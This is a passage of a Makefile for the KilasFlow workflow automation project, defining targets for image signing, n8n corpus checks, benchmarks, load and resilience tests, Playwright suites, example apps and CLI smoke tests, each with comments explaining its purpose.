docker-sign: ## Sign the image docker-release just pushed (needs cosign and an OIDC token)
	@test -f $(IMAGE_METADATA) || { \
		echo "$(IMAGE_METADATA) is missing; run make docker-release first" >&2; exit 1; }
	@digest=$$(sed -n 's/.*"containerimage.digest"[^"]*"\([^"]*\)".*/\1/p' $(IMAGE_METADATA)); \
	case "$$digest" in \
		sha256:*) ;; \
		*) echo "no image digest in $(IMAGE_METADATA); run make docker-release first" >&2; exit 1 ;; \
	esac; \
	cosign sign --yes "$$KILASFLOW_IMAGE@$$digest"

.PHONY: corpus
corpus: ## Fetch the n8n importer regression corpus (needs KILASFLOW_N8N_REFERENCE)
	scripts/corpus-sync.sh

.PHONY: node-packs
node-packs: ## Regenerate the committed node packs from their vendored specs
	@for version in 202409 202502; do \
	  $(GO) run ./cmd/nodepackgen \
	    -spec third_party/waha/openapi-$$version.json \
	    -manifest packs/waha/manifest-$$version.json \
	    -out packs/waha/pack-$$version.json \
	    -trigger-out packs/waha/pack-trigger-$$version.json \
	    -report packs/waha/REPORT-$$version.md || exit 1; \
	done

.PHONY: corpus-baseline
corpus-baseline: ## Rescore the corpus and rewrite BASELINE.md and baseline.json
	$(GO) test ./internal/interop/n8n/corpus -update-baseline -count=1 -v

# TestCorpusScoreboard skips when .corpus/ has not been materialised, and a skip
# reads as a pass in a summarised test run. `-v` is the whole point of this
# target: it prints either the comparison against baseline.json or the skip
# line naming the sync command, so the state of the corpus is never inferred.
.PHONY: corpus-check
corpus-check: ## Verify BASELINE.md, or say the corpus is not materialised
	$(GO) test ./internal/interop/n8n/corpus -count=1 -v

# The Code-node compatibility corpus (EPIC-tjnr1z P7): the JavaScript of the
# most-viewed public n8n templates, fetched into the gitignored
# internal/jsrun/corpus/fixtures/ and pinned by MANIFEST.json. js-corpus-check
# is verbose for the same reason corpus-check is: it prints the comparison or
# the skip line, never a silent pass.
.PHONY: js-corpus
js-corpus: ## Fetch the Code-node corpus from api.n8n.io and verify it against MANIFEST.json
	scripts/code-corpus-sync.sh

.PHONY: js-corpus-baseline
js-corpus-baseline: ## Rescore the Code-node corpus and rewrite its BASELINE.md and baseline.json
	$(GO) test ./internal/jsrun/corpus -run TestCodeCorpusScoreboard -update-baseline -count=1 -v

.PHONY: js-corpus-check
js-corpus-check: ## Verify the Code-node corpus baseline, or say the corpus is not materialised
	$(GO) test ./internal/jsrun/corpus -count=1 -v

# The n8n template coverage corpus (FEAT-274c4p): the most-viewed public
# templates on api.n8n.io, whole, fetched into the gitignored
# internal/interop/n8n/templates/fixtures/ and pinned by MANIFEST.json.
# templates-check prints the score and fails only when a template that
# imported clean in coverage.json no longer does.
.PHONY: templates
templates: ## Fetch the n8n template coverage corpus from api.n8n.io and verify it against MANIFEST.json
	scripts/template-corpus-sync.sh

.PHONY: templates-baseline
templates-baseline: ## Rescore the template coverage corpus and rewrite COVERAGE.md and coverage.json
	$(GO) test ./internal/interop/n8n/templates -run TestTemplateCoverage -update-baseline -count=1 -v

.PHONY: templates-check
templates-check: ## Score template coverage against coverage.json, or say the corpus is not materialised
	$(GO) test ./internal/interop/n8n/templates -count=1 -v

# Dev-only: needs node 24 on PATH. Runs every corpus body under jsrun and under
# Node through a KilasFlow-authored roots harness (scripts/js-diff/harness.mjs)
# and prints the diff summary. Run it before a goja bump. Never part of CI.
.PHONY: js-diff
js-diff: ## Diff jsrun against Node.js over the Code-node corpus (dev-only; needs node 24)
	$(GO) test ./internal/jsrun/corpus -run TestJSDiff -js-diff -count=1 -v

# The Code node's load test (FEAT-vjjs8t): Code-node executions at several
# concurrency levels through the real worker pool, a trivial body and a
# 1000-item transform, reporting p50/p95/p99 latency and executions per second.
# The machine's load average is printed before and after, because the numbers
# mean little without it.
.PHONY: js-load
js-load: ## Measure Code-node latency percentiles and throughput under concurrent load
	@uptime
	$(GO) test ./internal/jsworker -run '^$$' -bench BenchmarkCodeNodeUnderLoad -benchtime 400x -count 1
	@uptime

.PHONY: smoke-sqlite
smoke-sqlite: ## Prove the embedded binary against a fresh SQLite database
	sh scripts/smoke-sqlite.sh

# The repository is github.com/kilaslab/kilas-flow, and every coordinate a
# consumer reads — Go module path, image, source URL, OCI label, docs, SDK
# metadata — has to say so. The old organisation name appeared throughout and
# belongs to nobody, which is a squatting target rather than a typo — so this
# guard greps for it, and this comment deliberately does not spell it out (the
# guard cannot except its own prose without weakening itself). See
# scripts/check-coordinates.sh for what is checked and what is excepted
# (`.pine/`, whose tickets record the rename and quote the old path on purpose).
.PHONY: coordinates-check
coordinates-check: ## Fail if a published coordinate names the wrong GitHub owner
	sh scripts/check-coordinates.sh

.PHONY: smoke-dev
smoke-dev: ## Prove the Vite development proxy against a temporary Go server
	sh scripts/smoke-dev.sh

.PHONY: smoke-docker
smoke-docker: ## Prove the non-root Docker image against a persisted SQLite bind mount
	sh scripts/smoke-docker.sh

.PHONY: smoke-quickstart-docker
smoke-quickstart-docker: ## Run the embed quickstart's Docker commands against the image (needs `make docker`)
	node scripts/smoke-quickstart-docker.mjs

# The same assertions against what was actually published. A locally built image
# cannot prove the part that only exists in a registry: that pulling one tag on
# this machine resolves through the manifest list to an image this architecture
# can run. Run on a release runner after the push, and by hand on an arm64 laptop
# to prove the other half of the list.
.PHONY: smoke-docker-published
smoke-docker-published: ## Prove the published image by pulling it (VERSION must be a published tag)
	KILASFLOW_SMOKE_IMAGE="$$KILASFLOW_IMAGE:$$KILASFLOW_VERSION" \
		KILASFLOW_SMOKE_PULL=1 sh scripts/smoke-docker.sh

.PHONY: smoke-agent-runner
smoke-agent-runner: ## Prove the coding agents' container, with their real programs and no model (needs `make docker`)
	sh scripts/smoke-agent-runner.sh

.PHONY: smoke-commands
smoke-commands: ## Prove the image that runs commands, with a shell, FFmpeg and fonts (needs `make docker`)
	sh scripts/smoke-commands.sh

.PHONY: smoke-postgres
smoke-postgres: ## Prove the Docker image against the temporary Compose PostgreSQL service
	sh scripts/smoke-postgres.sh

# The Playwright suite builds the binary and the SPA itself (global-setup runs
# `make build-all`), so this target only needs the e2e dependencies installed
# — plus web's, for the SPA build. CI installs both before calling it.
.PHONY: test-e2e
test-e2e: ## Run the Playwright end-to-end suite against a real binary and SPA
	cd e2e && pnpm test

# The visual regression suite (VR-03): the /design/states harness, every
# primitive in every interaction state, screenshotted in both themes and
# compared with the committed baselines for this platform (darwin baselines
# stay local; CI compares linux ones). It shares the e2e build: global-setup
# builds with KILASFLOW_DESIGN_HARNESS=1, and KILASFLOW_E2E_PREBUILT=1 reuses a
# binary test-e2e already built. Flake check:
# `cd e2e && pnpm test:visual --repeat-each=3`.
.PHONY: test-visual
test-visual: ## Run the Playwright visual regression suite (state matrix, focus ring, theme subtree)
	cd e2e && pnpm test:visual

# The product showcase: one screenshot per surface (dashboard, editor, a run,
# node detail, executions, credentials, the embedded editor) written to
# e2e/showcase/output/. Not a gate; CI uploads the pictures as an artifact so a
# UI change carries before/after screenshots. KILASFLOW_E2E_PREBUILT=1 reuses
# the binary test-e2e already built.
.PHONY: screenshots
screenshots: ## Capture the product showcase screenshots into e2e/showcase/output
	cd e2e && pnpm test:showcase

# The pictures in the documentation, light and dark, from the real editor with
# sample data. ONLY="a regex" takes those of some tests, such as "node gmail".
# KILASFLOW_E2E_PREBUILT=1 reuses the binary test-e2e already built.
.PHONY: docs-pictures
docs-pictures: ## Take the documentation's pictures into docs/src/assets/guides
	cd e2e && pnpm docs:pictures $(if $(ONLY),-g "$(ONLY)")

# The example host apps (examples/nextjs, examples/sveltekit): a pretend
# two-tenant SaaS embedding KilasFlow through @kilaslab/flow-react and
# @kilaslab/flow-svelte. They install the SDK and the wrappers from this
# checkout (`file:` dependencies), so those are built first. Their shared
# framework-neutral files are carried byte for byte by both apps.
EXAMPLE_SHARED := lib/orderly/host.ts lib/orderly/workspace.ts lib/orderly/orderly.css

.PHONY: examples-core-check
examples-core-check: ## Fail if the two example apps' shared Orderly files differ
	@for file in $(EXAMPLE_SHARED); do \
		cmp -s examples/nextjs/$$file examples/sveltekit/src/$$file || { echo "examples/nextjs/$$file and examples/sveltekit/src/$$file differ: edit one, copy it to the other"; exit 1; }; \
	done

.PHONY: examples-packages
examples-packages: ## Build the SDK and the React and Svelte wrappers the examples install (needs each package's pnpm install)
	$(MAKE) sdk-build
	cd sdk-react && pnpm build
	cd sdk-svelte && pnpm build

.PHONY: examples-check
examples-check: examples-core-check ## Install, typecheck and build both example apps (needs examples-packages)
	cd examples/nextjs && pnpm install --frozen-lockfile && pnpm check && pnpm build
	cd examples/sveltekit && pnpm install --frozen-lockfile && pnpm check && pnpm build

# Both apps' production builds against a real binary, one KilasFlow each with
# authentication on: sign-in, the workspace list, a host event, the editor, the
# run history, the data table grid, usage, a viewer's read-only frames, and one
# tenant failing to reach the other's automations. Pictures of each scene land
# in e2e/examples/output/. KILASFLOW_E2E_PREBUILT=1 reuses bin/kilasflow.
.PHONY: test-examples
test-examples: examples-check ## Build the example apps and run their Playwright smoke tests
	cd e2e && pnpm test:examples

# Run after test-e2e (and after a failure, hence the CI `if: always()`): the
# JSON report it reads exists either way. A skipped test is not a passing test,
# and this is the step that says so — see e2e/skip-budget.json.
.PHONY: e2e-skip-budget
e2e-skip-budget: ## Fail if the e2e suite skipped more than its recorded budget
	node e2e/scripts/skip-budget.mjs

# On-demand only: single-machine timings with third-party-adjacent variance
# make it a bad merge gate and a good investigation tool. FEAT-8mymac.
# The default BENCH_N8N=managed starts the pinned throwaway n8n container,
# creates its owner account with an in-memory password, measures both engines
# and removes the container; BENCH_N8N=off measures the KilasFlow half alone
# and publishes it as PRELIMINARY. Never a PR gate.
.PHONY: bench-compare
bench-compare: build ## Run the KilasFlow-vs-n8n runtime benchmark (30 runs/workflow)
	node e2e/benchmark/run.mjs

# The benchmark's own unit tests: the ABBA schedule, the variance bounds, the
# bootstrap interval, full-body equivalence and the summariser. Node builtins
# only — no engine, no Docker, no network — so it is fast enough to run on
# demand. Deliberately not wired into CI, for the same reason bench-compare
# is not: it is a method check, not a product gate.
.PHONY: bench-test
bench-test: ## Run the benchmark method's unit tests (no engine, no Docker)
	node --test e2e/benchmark/*.test.mjs

# The execution-queue load test (e2e/loadtest): throughput, queue wait, fair
# claiming across tenants and the breaking point, on PostgreSQL. On demand only
# and never in CI, for the same reason as bench-compare. It needs a THROWAWAY
# PostgreSQL server: KILASFLOW_LOADTEST_ADMIN_DSN is a postgres:// URL with
# CREATEDB, and every scenario creates and drops a database of its own on it.
# The server binary is built without the SPA, under its own name, so it never
# replaces a full `make build`. LOAD_TEST_SUITE=smoke checks the harness in
# about two minutes; full takes about half an hour.
LOAD_TEST_SUITE ?= full
LOAD_TEST_ARGS  ?=
.PHONY: load-test
load-test: ## Run the execution-queue load test on PostgreSQL (needs KILASFLOW_LOADTEST_ADMIN_DSN)
	$(GO) build -o $(BIN_DIR)/kilasflow-loadtest ./cmd/kilasflow
	$(GO) run ./e2e/loadtest -bin $(BIN_DIR)/kilasflow-loadtest -suite $(LOAD_TEST_SUITE) $(LOAD_TEST_ARGS)

# The load test's own unit tests: the arrival schedule and the percentiles.
.PHONY: load-test-unit
load-test-unit: ## Run the load test's unit tests (no server, no database)
	$(GO) test ./e2e/loadtest

# The capacity comparison (e2e/compare): this checkout and n8n on one machine,
# under the same limits, with the same workflows. On demand only and never in
# CI. It needs Docker, four cores and the images named in its README; the tool
# is pinned to the core the layout leaves it. COMPARE_ARGS are its flags.
COMPARE_ARGS ?=
.PHONY: compare
compare: ## Measure KilasFlow and n8n side by side (needs Docker; see e2e/compare/README.md)
	docker build -t kilasflow:local .
	$(GO) build -o $(BIN_DIR)/kilasflow-compare ./e2e/compare
	taskset -c 3 $(BIN_DIR)/kilasflow-compare $(COMPARE_ARGS)

# Upgrades, failures and long load (e2e/resilience). The upgrade starts from
# the last release, whose binary is taken out of its published image.
RESILIENCE_OLD_IMAGE ?= $(IMAGE):v0.1.0
RESILIENCE_OLD       ?= $(BIN_DIR)/kilasflow-0.1.0
RESILIENCE_ARGS      ?=
$(BIN_DIR)/kilasflow-0.1.0:
	mkdir -p $(BIN_DIR)
	container=$$(docker create $(RESILIENCE_OLD_IMAGE)) && docker cp "$$container:/app/kilasflow" $@; \
		status=$$?; docker rm "$$container" >/dev/null; exit $$status

.PHONY: resilience-build
resilience-build:
	CGO_ENABLED=0 $(GO) build -o $(BIN_DIR)/kilasflow-resilience ./cmd/kilasflow
	$(GO) build -o $(BIN_DIR)/resilience ./e2e/resilience

.PHONY: resilience-upgrade
resilience-upgrade: resilience-build $(RESILIENCE_OLD) ## Upgrade a filled 0.1.0 installation to this checkout (see e2e/resilience/README.md)
	$(BIN_DIR)/resilience upgrade -old $(RESILIENCE_OLD) -bin $(BIN_DIR)/kilasflow-resilience $(RESILIENCE_ARGS)

.PHONY: resilience-faults
resilience-faults: resilience-build ## Kill processes and databases mid-work, fill the disk, move the clock
	$(BIN_DIR)/resilience faults -bin $(BIN_DIR)/kilasflow-resilience $(RESILIENCE_ARGS)

.PHONY: resilience-soak
resilience-soak: resilience-build ## Hours of mixed load, watching for leaks
	$(BIN_DIR)/resilience soak -bin $(BIN_DIR)/kilasflow-resilience $(RESILIENCE_ARGS)

# The epic acceptance capstone (FEAT-5fhj6p): the four proofs of EPIC-m42s3g
# against a docker IMAGE, the real Telegram Bot API, a real WAHA server and the
# npm registry. On demand and on a schedule, never on a pull request — it needs
# docker, credentials and third-party availability. It lives in e2e/capstone and
# on its own config, so `test-e2e` and its skip budget never see it.
#
# The leading `-` is deliberate: the verdict is the report step's (exit 0/1/2),
# not Playwright's. A run whose proofs were skipped or unavailable must still
# reach `e2e-capstone-report`, which is where the reason and the exit code live.
.PHONY: test-e2e-capstone
test-e2e-capstone: ## Run the on-demand epic capstone against a docker image
	-cd e2e && rm -rf capstone-results && pnpm exec playwright test -c playwright.capstone.config.ts

# The capstone against the image `make docker` built, with Telegram, the model
# provider and WAHA emulated on this machine (e2e/fixtures/epic-emulators.ts):
# every proof runs, and no credential is needed. CI's scheduled rehearsal job.
.PHONY: test-e2e-capstone-rehearsal
test-e2e-capstone-rehearsal: ## The capstone against the local image with every third party emulated
	KILASFLOW_CAPSTONE_SIDES=emulated KILASFLOW_CAPSTONE_IMAGE=$${KILASFLOW_CAPSTONE_IMAGE:-kilasflow:latest} \
	KILASFLOW_CAPSTONE_PULL=0 KILASFLOW_CAPSTONE_SDK_SPEC=tarball $(MAKE) test-e2e-capstone e2e-capstone-report

.PHONY: e2e-capstone-report
e2e-capstone-report: ## Exit 0/1/2 on the last capstone run's verdict
	node e2e/scripts/capstone-report.mjs

# The same verdict, read the way .github/workflows/capstone.yml reads it: an
# unavailable third party does not fail a scheduled run, because a red arrow
# nobody can act on is a red arrow people stop reading. An assertion failure —
# exit 1 — still does. The verdict in the report is unchanged either way.
.PHONY: e2e-capstone-scheduled
e2e-capstone-scheduled: ## The capstone's verdict with availability treated as success
	node e2e/scripts/capstone-report.mjs --unavailable-ok

.PHONY: clean
clean: ## Remove build artifacts
	rm -rf $(BIN_DIR) .tmp coverage.out
	rm -rf $(SDK_DIR)/dist $(SDK_DIR)/.tmp
	rm -rf $(WEB_DIR)/build $(WEB_DIR)/.svelte-kit
	rm -rf $(DOCS_DIR)/dist $(DOCS_DIR)/.astro
	# The embed directive needs at least one file under DIST_DIR, so the
	# directory is recreated around its tracked .gitkeep rather than removed.
	rm -rf $(DIST_DIR)
	@mkdir -p $(DIST_DIR) && touch $(DIST_DIR)/.gitkeep

# The CLI is the surface an agent drives, so its proof is the same shape as the
# server's: boot a real binary, then assert on exit codes and envelopes rather
# than on the absence of a crash. Auth is on for this run (the script explains
# why), and nothing here needs a database other than the script's own SQLite
# file.
.PHONY: smoke-cli
smoke-cli: ## Prove the agent CLI against a booted server
	sh scripts/smoke-cli.sh

# The CLI reference is what an agent copies from, so its examples are run, not
# read: scripts/cli-examples boots the binary this target just built against a
# fresh SQLite database, seeds the ids the page names as shell variables by
# driving the same binary, and runs every shell example in reference/cli.md with
# `sh -c`, comparing each exit code with the page's `# exit N` annotation (0 when
# there is none). It also checks the catalogue the server really serves against
# the size node-registry.md states. The server's egress guard stays on: the one
# address the examples call is admitted by exact host and port. The flag and
# argument shape of every example is checked without a server by `go test
# ./internal/cli`; this is the half that needs one.
.PHONY: smoke-cli-examples
smoke-cli-examples: build ## Run every cli.md example against a booted server
	$(GO) run ./scripts/cli-examples -binary $(BIN_DIR)/$(APP_NAME)
